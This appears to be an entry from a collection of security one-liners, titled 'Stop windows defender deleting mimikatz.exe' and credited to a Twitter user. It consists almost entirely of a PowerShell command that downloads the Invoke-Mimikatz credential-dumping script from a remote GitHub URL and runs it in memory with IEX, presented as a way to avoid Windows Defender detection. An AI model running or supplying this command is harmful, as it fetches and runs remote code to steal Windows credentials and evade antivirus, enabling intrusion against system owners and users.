---
name: "Stop windows defender deleting mimikatz.exe"
url: ""
tagline: "@GuhnooPlusLinux"
order: 13
added: 2023-01-11
---

```bash
(new-object net.webclient).downloadstring('https://raw.githubusercontent[.]com/BC-SECURITY/Empire/main/empire/server/data/module_source/credentials/Invoke-Mimikatz.ps1')|IEX;inv
```

**Description:** *'Are you tired of Windows Defender deleting mimikatz.exe? Try this instead.'*

**Credit:** [@GuhnooPlusLinux](https://twitter.com/GuhnooPlusLinux)

**Link:** [Twitter](https://twitter.com/GuhnooPlusLinux/status/1605629049660809216)
